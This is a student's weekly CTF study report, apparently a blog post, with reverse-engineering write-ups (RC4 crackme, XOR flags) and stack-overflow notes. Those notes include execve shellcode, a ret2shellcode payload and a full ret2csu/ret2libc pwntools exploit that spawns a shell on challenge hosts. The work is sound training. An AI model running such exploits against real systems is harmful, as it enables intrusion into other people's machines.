---
title: "第十一周周报（实验室第六周）"
published: 2026-11-29
description: "第十一周周报：RE 方向的勒索病毒分析、sign-ezc++、逆向4，Pwn 方向与 PE 结构基础（堆栈、基地址与偏移）。"
tags: ["周报", "逆向", "CTF", "Pwn"]
series: "本周幕报"
category: "本周幕报"
slug: "1-week-11"
---

##  Re
### ctf+
#### 勒索病毒
##### 信息获取
首先运行一下，获取一些信息

![](/images/1-week-11/q01.png)

![](/images/1-week-11/q02.png)

文件为PE32位结构

C语言，入口点0040123f，基址00400000，无壳

##### 反汇编
用IDA打开反汇编

main函数地址为00401D50

查看伪代码

![](/images/1-week-11/q03.png)

不看前面这些，看后面有个校验对比sub_401069进去有跳转sub_401A70

```c
char __cdecl sub_401A70(char *Str, char *Str1)
{
    char v3; // [esp+0h] [ebp-E4h]
    signed int i; // [esp+D0h] [ebp-14h]
    signed int v5; // [esp+DCh] [ebp-8h]

    __CheckForDebuggerJustMyCode(&unk_40B027);
    v5 = strlen(Str);		//v5是长度
    for ( i = 0; i < v5; ++i )
        Str1[i] += Str[i] ^ 0x1F;
    if ( !strcmp(Str1, "DH~mqqvqxB^||zll@Jq~jkwpmvez{") )
        sub_401037((char *)&Format__4, v3);
    else
        sub_401037("Error!\n", v3);
    return *Str1;
}
```

这里用用户输入与0x1F进行异或然后与"DH~mqqvqxB^||zll@Jq~jkwpmvez{"进行比对

![](/images/1-week-11/q04.png)

即异或回去就获得了key"[Warnning]Access_Unauthorized"

然后看它后面的校验sub_401028---->sub_4014E0

外层

![](/images/1-week-11/q05.png)

可以每个都进去看一下，进行判断是不是标准RC4

##### 解密
这道题可以用脚本也可以用工具

核心数据获取

用HxD打开enflag![](/images/1-week-11/q06.png)

获得密文："C3 82 A3 25 F6 4C 36 3B 59 CC C4 E9 F1 B5 32 18 B1 96 AE BF 08 35C3 82 A3 25 F6 4C 36 3B 59 CC C4 E9 F1 B5 32 18 B1 96 AE BF 08 35"

###### 工具
cyberchefcyberchef

![](/images/1-week-11/q07.png)

###### 脚本
```python
def rc4_decrypt(key, ciphertext_hex):
    ciphertext = bytes.fromhex(ciphertext_hex)

    S = list(range(256))
    j = 0

    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256
        S[i], S[j] = S[j], S[i]

    i = j = 0
    plaintext = []
    for byte in ciphertext:
        i = (i + 1) % 256
        j = (j + S[i]) % 256
        S[i], S[j] = S[j], S[i]
        k = S[(S[i] + S[j]) % 256]
        plaintext.append(byte ^ k)
    
    return bytes(plaintext)

key = b"[Warnning]Access_Unauthorized"
ciphertext_hex = "C382A325F64C363B59CCC4E9F1B53218B196AEBF0835"

plaintext = rc4_decrypt(key, ciphertext_hex)
print(f"解密结果: {plaintext.decode()}")
```

##### 解密结果
 flag{RC4&->ENc0d3F1le}、

#### sign-ezc++
##### 信息获取
###### 题目下载
[sign.exe](https://files.nssctf.cn/1a56c6e7c4d74091bf01bb169770254a?response-content-disposition=attachment;filename=sign.exe)

首先下载下来是sign.exe文件

DIE

![](/images/1-week-11/q08.png)

PE64文件，入口点0x4014b0，win系统，C语言，无附加壳

##### 反汇编
![](/images/1-week-11/q09.png)

进入main函数，发现特殊命名空间Human，左侧函数列表搜索Human

![](/images/1-week-11/q10.png)

Human::give_flag找到这个进入

![](/images/1-week-11/q11.png)

数组'flag'进入![](/images/1-week-11/q12.png)

##### 脚本
```python
s = '44h, 59h, 49h, 5Eh, 4Ch, 71h, 7Eh, 62h, 63h, 79h, 55h, 63h, 79h, 55h, 44h, 43h, 59h, 4Bh, 55h, 78h, 6Fh, 55h, 79h, 63h, 6Dh, 64h, 77h, 14h'
str = []

str1 = s.split(", ")
for letter in str1:
    str.append(letter.rstrip("h"))

str = [int(x, 16) for x in str]

for i in str:
    print(chr(i ^ 0xA), end="")
```

NSSCTF{this_is_NISA_re_sign}

#### 逆向4
##### 信息获取
###### 题目下载
[https://ctf.show/files/64f989f3b6b87ff7a1859796e7c1b90d/mingyue.exe?token=eyJ1c2VyX2lkIjoxMDU4NiwidGVhbV9pZCI6bnVsbCwiZmlsZV9pZCI6MTM4fQ.awVyeQ.KmuJr7t2CBvMU8E0gIAupB9bVIA](https://ctf.show/files/64f989f3b6b87ff7a1859796e7c1b90d/mingyue.exe?token=eyJ1c2VyX2lkIjoxMDU4NiwidGVhbV9pZCI6bnVsbCwiZmlsZV9pZCI6MTM4fQ.awVyeQ.KmuJr7t2CBvMU8E0gIAupB9bVIA)

###### DIE查看
![](/images/1-week-11/q13.png)

程序基址0x140000000，程序入口点，0x1400015a4，PE64文件，VS编写C语言

##### 反汇编
![](/images/1-week-11/q14.png)

有三个函数，前两个都不知道有什么用处，进去了，发现没啥东西

进入sub_1400010E0--->然后继续查看sub_140001220

这两个是这道题的主要核心函数

首先进入sub_140001220

aV4pY59         db '/..v4p$$!>Y59-'

这是这道题的密文，然后与7进行异或，获得

密文: /  .  .  v  4  p  $  $  !  >  Y  5  9  -

 与7^: (  )  )  q  3  w  #  #  &  9  ^  2  >  *

然后与字符表进行比对

字符表：a4890572163qwe  db ')(*&^%489$!057@#><:2163qwe'

)(*&^%489$!057@#><:2163qwe按顺序进行排序坐下标1 , 0, 0, 23, 22, 24, 15, 15, 3, 8, 4, 19, 16, 2

然后获得的数字*26就可以获得flag

2484524302484524302

![](/images/1-week-11/q15.png)



## Pwn
### 知识点学习
#### 栈溢出
名词

栈(stack)

寄存器

程序运行时的一个大抽屉柜，每个抽屉有编号（叫地址），能存数据

这块内存专门用来存放「函数调用时的临时东西」，一个函数一个格子，函数结束就撕掉

CPU 手里的小本子，不用去内存翻，速度极快。rsp 记着栈当前顶在哪，rbp 记着当前函数格子的底，rip 记着下一条要执行的指令在哪

所以栈溢出就是数据写过界了，将其他数据覆盖掉了

<details class="lake-collapse"><summary id="u5269270a"><span class="ne-text">内存样式</span></summary><p id="u9fe3f5e3" class="ne-p"><span class="ne-text">高地址</span></p><p id="uca67ed46" class="ne-p"><span class="ne-text">┌───────────────┐</span></p><p id="ubc1f3227" class="ne-p"><span class="ne-text">│     栈 stack                   │ ← 局部变量、函数调用信息，向【低地址】长</span></p><p id="u7ec011bb" class="ne-p"><span class="ne-text">├───────────────┤</span></p><p id="uaebb8601" class="ne-p"><span class="ne-text">│                                    │</span></p><p id="u5077beb6" class="ne-p"><span class="ne-text">│   （空洞）                   │</span></p><p id="u91194126" class="ne-p"><span class="ne-text">│                                    │</span></p><p id="u640b1341" class="ne-p"><span class="ne-text">├───────────────┤</span></p><p id="u5b1edaca" class="ne-p"><span class="ne-text">│    堆 heap                   │ ← malloc 出来的东西，向【高地址】长</span></p><p id="ua3bdf462" class="ne-p"><span class="ne-text">├───────────────┤</span></p><p id="ua3d6fc06" class="ne-p"><span class="ne-text">│  .bss / .data                 │ ← 全局变量、静态变量</span></p><p id="u8213e79d" class="ne-p"><span class="ne-text">├───────────────┤</span></p><p id="u88813945" class="ne-p"><span class="ne-text">│   .text 代码段                │ ← 你的汇编指令</span></p><p id="u1993cfe6" class="ne-p"><span class="ne-text">└───────────────┘</span></p><p id="ueed59e5a" class="ne-p"><span class="ne-text">低地址</span></p></details>
```c
int  g = 10;            // 全局变量  → 在 .data 段
char *p = malloc(100);  // 堆上分配  → 在 heap
void f() {
    int x = 5;          // 局部变量  → 在 stack
}
```

当函数被调用时，栈上发生了什么变化

首先当函数被调用时，把下一条指令的地址压进栈(返回值return address)，存在rip中；然后跳进函数中

进去后，函数自己再做一套 搭格子 动作（叫函数序言 prologue）

```z80
push rbp          ; 把调用者的 rbp 保存到栈上（旧栈底）
mov  rbp, rsp     ; 让 rbp = 当前栈顶，从此刻起 rbp 就是本函数的"底"
sub  rsp, 0x20    ; 栈顶往下挪 0x20 字节，给局部变量腾地方
```

函数结束时的 拆格子（epilogue）

```z80
leave             ; 等于 mov rsp, rbp; pop rbp  —— 栈顶收回到本函数底，恢复旧 rbp
ret               ; 从栈顶 pop 出返回地址，跳过去
```

返回地址在局部变量(高地址)一侧时，如果局部变量写超时则会覆盖旧的rbp，然后踩到返回值

`gets`这种函数不检查长度，而 C 语言也不会自动帮你拦住它。程序信任了输入，输入却越界了

栈溢出发生时都发生了什么

```z80
输入前：
buf[16]              old_ebp        ret_addr
[00 00 ... 00]       [ef be .. ..]  [0x080484xx]

输入 28 个 'A' 后（'A' = 0x41）：
buf[16]              old_ebp        ret_addr
[41 41 ... 41]       [41 41 41 41]  [41 41 41 41]   ← 返回地址被改成了 0x41414141
```

所以EIP就被覆盖修改了

栈溢出长度：

例如上面buf[16]

偏移量 = buf 到 rbp 的距离 + 保存的 rbp 大小

       = 0x10 + 4   （32 位程序）

       = 0x10 + 8   （64 位程序）)

##### 栈溢出能干什么：控制流劫持
栈溢出的本质不是把栈写坏了，而是把返回地址改了

函数执行 `ret` 时，CPU 会从栈顶弹出一个地址，然后跳过去执行。这个地址本来应该是「调用者的下一条指令」，但我们通过溢出把它改成了任意值，于是 CPU 就跳到了我们指定的地方——这叫控制流劫持（Control Flow Hijacking）。

即栈溢出 = 拿到了 下一条指令去哪里的 决定权

##### 栈对齐
###### 什么是对齐
一个地址可以被某个数整除，就说它 对齐 到那个数。 16 字节对齐 = 地址是 16 的倍数 = 地址写成十六进制，最后一位是 0。

看地址的最后一位十六进制数。

+ `0` → 16 对齐
+ `8` → 8 对齐，但不是 16 对齐
+ `4`、`c` → 4 对齐
+ 其它 → 不齐

###### 表现：怎么认出是对齐问题
三个信号，中一个就怀疑它：

1.gdb 里崩在 `movaps` / `movdqa`，`bt` 显示在 libc 里

2.地址明明全对，但程序一声不响就退出

3.本地一跳 `system` 就 `SIGSEGV`

###### 怎么解决
垫一个ret(return)，因为ret的结果就是rsp + 8，正好补齐8字节

怎么找：IDA中搜索，Alt + B搜索C3(ret)

![](/images/1-week-11/q16.png)

##### 栈溢出的打法
###### 1.ret2text
适用条件：程序里自带后门函数（比如 `system("/bin/sh"`）

核心思路：直接把返回地址改为后门地址

###### **例题：ret2text**
node4.anna.nssnode.cn:27621

![](/images/1-week-11/q17.png)

![](/images/1-week-11/q18.png)

ida打开发现有后门shell     /bin/sh

进入main函数

找到buf(64)，然后偏移量 = 64 +  8 = 72

```plain
4014C2  lea       rax, aBinSh        ; "/bin/sh"
4014C9  mov       rdi, rax           ; command
4014CC  call      _system            ; system("/bin/sh")
```

![](/images/1-week-11/q19.png)

获得flag

###### 2.ret2shellcode
适用条件：NX 关闭（栈可执行）

核心思路：把 shellcode 写在栈上，返回地址指向栈

###### 例题ret2shellcode
node5.anna.nssnode.cn:22343

![](/images/1-week-11/q20.png)

![](/images/1-week-11/q21.png)

首先栈不可执行，但可以放心溢出，全局变量地址固定

这道题有源码

```c
#include<stdio.h>
char buff[256];                       // 全局数组，在 .bss 段
int main()
{
    setbuf(stdin,0);                  // 关掉输入缓冲
    setbuf(stderr,0);
    setbuf(stdout,0);                 // 关掉输出缓冲

    mprotect((long long)(&stdout)&0xfffffffffffff000, 0x1000, 7);
    // ↑ 关键！把 &stdout 所在的那一页内存权限改成 7 = RWX（可读+可写+可执行）

    char buf[256];                    // 局部数组，在栈上
    memset(buf,0,0x100);              // 清零
    read(0,buf,0x110);                // ← 漏洞：读 0x110=272 字节进 256 字节的 buf
    strcpy(buff,buf);                 // 把 buf 的内容复制到全局 buff
    return 0;
}
```

buf 大小 = 0x100 = 256

read 读  = 0x110 = 272

多出来   = 16 字节  → 正好盖掉 rbp + 返回地址

算偏移 = buf(256) + 8 = 264

bss:00000000004040A0 buff            db 100h dup(?)          ; DATA XREF: main+B0↑o

![](/images/1-week-11/q22.png)

.bss:0000000000404060 stdout@@GLIBC_2_2_5 dq ?                ; DATA XREF: LOAD:0000000000400490↑o

现在算 mprotect 改的是哪一页：

0x404060  &  0xFFFFFFFFFFFFF000  =  0x404000

`& 0x...F000` 就是把地址的最后三位（页内偏移）清零，向下取整到 4KB 边界。

mprotect 改的是 `0x404000 ~ 0x405000` 这一页。

然后buff地址也在其中，所以buff被修改为可执行

:::warning
ret2shellcode，即控制程序执行 shellcode 代码。shellcode 指的是用于完成某个功能的汇编代码，常见的功能主要是获取目标系统的 shell。通常情况下，shellcode 需要我们自行编写，即此时我们需要自行向内存中填充一些可执行的代码。



说真的我不知道怎么写shellcode

然后让ai写了

xor rsi, rsi                         ; rsi = 0（第二个参数 argv = NULL）

push rsi                             ; 把 0 压栈，作为字符串的结尾

mov rbx, 0x68732f2f6e69622f          ; rbx = "/bin//sh"

push rbx                             ; 把字符串压栈

push rsp                             ; rsp 现在指着这个字符串

pop rdi                              ; rdi = 字符串地址（第一个参数）

xor rdx, rdx                         ; rdx = 0（第三个参数 envp = NULL）

push 59                              ; 59 = execve 的系统调用号

pop rax                              ; rax = 59

syscall                              ; 进入内核，执行 execve

字符：  /    b    i    n    /    /    s    h

ASCII：2F   62   69   6E   2F   2F   73   68

```python
from pwn import *
context.arch = 'amd64'

sc = bytes.fromhex('4831f65648bb2f62696e2f2f736853545f4831d26a3b580f05')  # 25字节 execve("/bin//sh")
assert b'\x00' not in sc                # 不能有 \0，否则 strcpy 截断

payload  = sc                           # shellcode 放最前
payload += b'\x90' * (264 - len(sc))    # 填到偏移 264
payload += p64(0x4040A0)                # 返回地址 → buff

io = process('./shellcode')             # 本地
# io = remote('node5.anna.nssnode.cn', 22343)   # 远程时换这行
io.send(payload)                        # 用 send
io.interactive()
```

获得flag

###### 3.ret2libc
适用条件：程序里没有后门，但能用 libc

核心思路：泄露 libc 基址 → 算出 `system` 和 `/bin/sh` 地址 → 再打一次

![](/images/1-week-11/q23.png)

不做了，没钱了



###### 4.ret2csu/SROP
适用条件：需要控制多个寄存器，或没有合适的 gadget

核心思路：借程序自带的代码片段凑出调用条件

###### 例题：ret2csu
node4.anna.nssnode.cn:28836

这道题也有源码

```c
#include<stdio.h>
void vuln()
{
     char buf[0x100];                 // 256 字节缓冲区
     write(1,"Input:\n",7);           // 打印 "Input:"
     read(0,buf,0x200);               // ← 读 512 字节进来！溢出 256 字节
     write(1,"Ok.\n",4);              // 打印 "Ok."
     return;
}
int main()
{
     setbuf(stdin,0);                 // 关掉输入缓冲，交互更实时
     setbuf(stderr,0);
     setbuf(stdout,0);                // 关掉输出缓冲，泄露能立刻看到
     write(1,"Start Your Exploit!\n",20);
     vuln();
}
```

分析得到：buf只有256字节，但是read却允许都512字节，多出来的字节都会直接冲向返回地址

首先checksec查看保护机制

![](/images/1-week-11/q24.png)

代码地址固定

可以直接覆盖返回地址

栈上 shellcode 跑不了

这道题的程序只导入了`write`、`read`、`setbuf` 三个外部函数，没有 system，没有 /bin/sh。

所以这题必须走 泄露 libc 地址 -> 算 system -> 二次攻击 的 ret2libc 路线。而 泄露 需要控制 `rdi/rsi/rdx` 三个寄存器——这正是 ret2csu 要登场的地方。

偏移量 = 0x100（buf 大小） + 8（PE64） = 0x108 = 264

在64位程序中函数参数不是压入栈的，而是存放在寄存器中

这道题的因为程序很小没有`pop/rsi/rdx`，所以需要去借用`__libc_csu_init` 的两段代码

![](/images/1-week-11/q25.png)

第一段：csu_pop (0x4012a6)

第二段：csu_call (0x401290)

先跳 csu_pop（设好 6 个寄存器 + 一个占位）

    |  ret

再跳 csu_call（把 r12/r13/r14 灌进 rdi/rsi/rdx，然后 call）

    |

call [r15 + rbx*8]  <- 这一下就是「调用任意函数」

寄存器映射表：

| 寄存器 | 变成哪个参数 | 说明 |
| --- | --- | --- |
| `r12` | `rdi`<br/>（第 1 参数） | 注意是 `r12d`<br/>，只取低 32 位 |
| `r13` | `rsi`<br/>（第 2 参数） |  |
| `r14` | `rdx`<br/>（第 3 参数） |  |
| `r15` | 函数指针所在的地址 | `call [r15+rbx*8]`<br/> 是「调用 r15 指向的内存里的函数」 |
| `rbx` | 循环计数 / 偏移 | 要 `rbx=0`<br/>，让 `[r15+0]`<br/> 正好是函数 |
| `rbp` | 循环结束条件 | 要 `rbp=1`<br/>，让 `add rbx,1`<br/> 后相等，只调一次 |


呃呃呃，nss没金币了打不开容器，没钱

算了不管了先做，后面的容器实在不行找人借

查看关键地址

| 名字 | 地址 | 说明 |
| --- | --- | --- |
| `vuln` | `0x401176` | 漏洞函数，打完要回来再打一次 |
| `write@got` | `0x404018` | 存 write 真实地址的地方 |
| `read@got` | `0x404028` | 存 read 真实地址的地方 |
| `csu_pop` | `0x4012a6` | 第一段 gadget |
| `csu_call` | `0x401290` | 第二段 gadget |
| `bss` | `0x404040` | 可写内存，用来放 `/bin/sh`<br/> 和 system 地址 |
| `ret` | `0x40101a` | 栈对齐用 |


libc偏移

| `write` | `0x114a20` |
| --- | --- |
| `system` | `0x50d60` |
| `/bin/sh` | `0x1d8698` |


![](/images/1-week-11/q26.png)

![](/images/1-week-11/q27.png)

最终的，因为我不会写，让ai写的

```python
#!/usr/bin/env python3
from pwn import *

context.arch = 'amd64'                    # 目标 64 位
context.log_level = 'info'                # 日志级别

HOST, PORT = 'node4.anna.nssnode.cn', 28836

CSU_POP   = 0x4012a6                      # csu 第一段：设寄存器
CSU_CALL  = 0x401290                      # csu 第二段：调函数
WRITE_GOT = 0x404018                      # write 的 GOT 地址
READ_GOT  = 0x404028                      # read 的 GOT 地址
VULN      = 0x401176                      # 漏洞函数，用来反复回打
BSS       = 0x404040                      # 可写内存
RET       = 0x40101a                      # 栈对齐用
OFFSET    = 0x108                         # 溢出偏移 264

# 题目给的 libc.so.6（Ubuntu GLIBC 2.35）的偏移
LIBC_WRITE  = 0x114a20                    # write 在 libc 里的偏移
LIBC_SYSTEM = 0x050d60                    # system 在 libc 里的偏移

io = remote(HOST, PORT)                   # 连远程

# ══════════════ 第 1 轮：write(1, write_got, 8) 泄露 ══════════════
io.recvuntil(b'Input:\n')
p1  = b'A' * OFFSET
p1 += p64(CSU_POP)                        # 进第一段 gadget
p1 += p64(0)                              # add rsp,0x8 的占位
p1 += p64(0)                              # rbx = 0
p1 += p64(1)                              # rbp = 1
p1 += p64(1)                              # r12 → rdi = 1（stdout）
p1 += p64(WRITE_GOT)                      # r13 → rsi = write_got
p1 += p64(8)                              # r14 → rdx = 8
p1 += p64(WRITE_GOT)                      # r15 → call [write_got]
p1 += p64(CSU_CALL)                       # 进第二段 gadget
p1 += p64(0) * 7                          # 循环退出后 pop 的 7 个值
p1 += p64(RET)                            # 对齐：多走一个 ret
p1 += p64(VULN)                           # 回到 vuln 再打
io.send(p1)

io.recvuntil(b'Ok.\n')
write_addr = u64(io.recvn(8))             # 收 8 字节 write 真实地址
libc_base  = write_addr - LIBC_WRITE      # 反推 libc 基址
system     = libc_base + LIBC_SYSTEM      # 算 system 地址
io.recvuntil(b'Input:\n')

# ══════════════ 第 2 轮：read(0, bss, 16) ══════════════
p2  = b'A' * OFFSET
p2 += p64(CSU_POP) + p64(0) + p64(0) + p64(1)
p2 += p64(0)                              # r12 → rdi = 0（stdin）
p2 += p64(BSS)                            # r13 → rsi = bss（写到哪）
p2 += p64(16)                             # r14 → rdx = 16（写多少）
p2 += p64(READ_GOT)                       # r15 → call [read_got]
p2 += p64(CSU_CALL) + p64(0) * 7
p2 += p64(RET) + p64(VULN)
io.send(p2)
io.send(b'/bin/sh\x00' + p64(system))     # 16 字节：字符串 + system 地址
io.recvuntil(b'Input:\n')

# ══════════════ 第 3 轮：system(bss) ══════════════
p3  = b'A' * OFFSET
p3 += p64(CSU_POP) + p64(0) + p64(0) + p64(1)
p3 += p64(BSS)                            # r12 → rdi = bss（"/bin/sh"）
p3 += p64(0)                              # r13（用不到）
p3 += p64(0)                              # r14（用不到）
p3 += p64(BSS + 8)                        # r15 → call [bss+8] = system
p3 += p64(CSU_CALL)
io.send(p3)

io.sendline(b'cat /flag')                 # shell 起来后读 flag
io.interactive()
```



###### 5.ORW
适用条件：程序启用了 seccomp 沙箱（禁掉 `execve`，`system("/bin/sh")` 用不了），NX 开启，目标是读服务器上的 `flag` 文件

核心思路：不用 shell，直接用 ROP 链依次调用 open → read → write 三个系统调用，把 flag 文件内容打印到屏幕上



栈溢出的解题流程，不管题目怎么变，都是这些

1. checksec        → 看开了哪些保护（决定能走哪条路）
2. 找漏洞点         → IDA 里找 gets / strcpy / read 的固定长度 / scanf("%s")
3. 确定偏移量       → 静态算 [rbp-0x??] 或 cyclic 动态测（上一节学过）
4. 找目标地址       → 后门函数地址 / system 地址 / shellcode 所在栈地址
5. 构造 payload     → b'A' * 偏移 + 目标地址（+ 参数）
6. 本地验证再打远程  → 本地拿 shell 成功后，改 remote(ip, port)

第 ① 步的 checksec 输出的四个保护，对应关系是这样的：

| 保护 | 含义（大白话） | 影响 |
| --- | --- | --- |
| Canary | 返回地址前有个随机数哨兵，被改就退出 | 不能直接盖返回地址，要先泄露 canary 再原样写回 |
| NX | 栈标记为不可执行 | 栈上写的 shellcode 跑不起来，ret2shellcode 失效 |
| PIE | 程序代码段地址随机化 | 后门地址每次运行都变，要先泄露程序基址 |
| RELRO | GOT 表是否可写 | 影响能不能改 GOT 表劫持函数（进阶内容） |






## 知识点
### PE结构
谁知道，到现在我还没看pe结构

#### 文章链接
[PE文件结构详解 --（完整版）_pe结构图下载-CSDN博客](https://blog.csdn.net/freeking101/article/details/102752048?ops_request_misc=elastic_search_misc&request_id=03c56ec3356f29f2a2863093cd691e60&biz_id=0&utm_medium=distribute.pc_search_result.none-task-blog-2~all~top_positive~default-2-102752048-null-null.142^v102^pc_search_result_base5&utm_term=pe%E7%BB%93%E6%9E%84&spm=1018.2226.3001.4187)



![](/images/1-week-11/q28.png)![](/images/1-week-11/q29.png)![](/images/1-week-11/q30.png)

#### 学习
PE（ Portable Execute）文件是Windows下可执行文件的总称，常见的有 DLL，EXE，OCX，SYS 等，这种文件格式仅用在 Windows 系列操作系统下。PE文件是指 32 位可执行文件，也称为PE32。64位的可执行文件称为 PE+ 或 PE32+，是PE(PE32)的一种扩展形式（请注意不是PE64)。

![](/images/1-week-11/q31.png)

PE文件的结构一般来说如下图所示：从起始位置开始依次是DOS头，NT头，节表 以及具体的节。

![](/images/1-week-11/q32.png)

> #### PE 文件的执行顺序
> 1. 当一个 PE 文件 被执行时，**PE 装载器** 首先检查 DOS header 里的 PE header 的偏移量。如果找到，则直接跳转到 PE header 的位置。
> 2. 当 PE装载器 跳转到 PE header 后，第二步要做的就是检查 PE header 是否有效。如果该 PE header 有效，就跳转到 PE header 的尾部。
> 3. 紧跟 PE header 尾部的是节表。PE装载器执行完第二步后开始读取节表中的节段信息，并采用文件映射（ 在执行一个PE文件的时候，Windows并不在一开始就将整个文件读入内存，而是采用与内存映射的机制，也就是说，**Windows装载器在装载的时候仅仅建立好虚拟地址和PE文件之间的映射关系，只有真正执行到某个内存页中的指令或者访问某一页中的数据时，这个页面才会被从磁盘提交到物理内存**，这种机制使文件装入的速度和文件大小没有太大的关系 ）的方法将这些节段映射到内存，**同时附上节表里指定节段的读写属性**。
> 4. PE文件映射入内存后，PE装载器将继续处理PE文件中类似 import table （输入表）的逻辑部分。
>
> 这四个步骤便是PE文件的执行顺序，具体细节读者可以参考相关文档。（以上四个步骤摘自《**黑客破解精通**》）
>

![](/images/1-week-11/q33.png)

##### DOS头
DOS头是用来兼容MS-DOS操作系统的，目的是当这个文件在 MS-DOS 上运行时提示一段文字，还有一个目的是，指明NT头在文件中的位置

##### NT头
NT头主要包含win PE文件的主要信息，其中包括'PE'样式的签名，PE文件头（IMAGE_FILE_HEADER）和 PE可选头（IMAGE_OPTIONAL_HEADER32）

##### 节表
节表是PE文件后续节的描述，然后win根据描述加载每一个节

##### 节
每个节实际上是一个容器，可以包含代码、数据等等，每个节可以有独立的内存权限，比如代码节默认有读/执行权限，节的名字和数量可以自己定义，未必是上图中的三个。

##### 相对虚拟地址RVA与虚拟地址VA
当一个PE文件被加载到内存后，或者是映射到内存中(我喜欢叫映射)，它在硬盘上时和在内存上是不一样的，被映射到内存以后其占用的虚拟地址空间要比在硬盘上占用的空间大一些，这是因为各个节在硬盘上是连续的，而在内存中是按页对齐的，所以加载到内存以后节之间会出现一些 “空洞” 。

:::warning
因为存在这种对齐，所以在 PE 结构内部，表示某个位置的地址采用了两种方式：

1. 针对在硬盘上存储文件中的地址，称为 原始存储地址 或 物理地址，表示 距离文件头的偏移。
2. 针对加载到内存以后映象中的地址，称为 相对虚拟地址（RVA），表示相对内存映象头的偏移。



##### 堆栈
堆栈里面的数据都是临时存进去的，用来作为参数，局部变量，计算的中间值，使用数据时，要先弹栈(pop)出栈使用数据，并清理堆栈上的数据。

CPU 的某些指令是需要使用绝对地址的，比如取全局变量 的地址，传递函数的地址，以及编译后的汇编指令中肯定需要用到绝对地址而不是相对映象头的偏移，因此 PE 文件会建议操作系统将其加载到某个内存地址（这个叫基地址。段地址其实就是一种基地址，但基地址并不等于就是段地址。所谓基地址 ( 可以理解为汇编中全局变量 )，顾名思义就可以理解为基本地址，他是相对偏移量的计算基准，即参考位置。基地址和偏移地址的概念：

[基地址和偏移地址的概念](https://blog.51cto.com/godben/1746144)，基地址 可以理解为 内存中整个 PE 文件的头地址，文件最开始的位置），编译器便根据这个地址求出代码中一些 全局变量 和 函数的地址，并将这些地址用到对应的指令中。

内存的物理地址 = 基地址 * 16 + 偏移地址
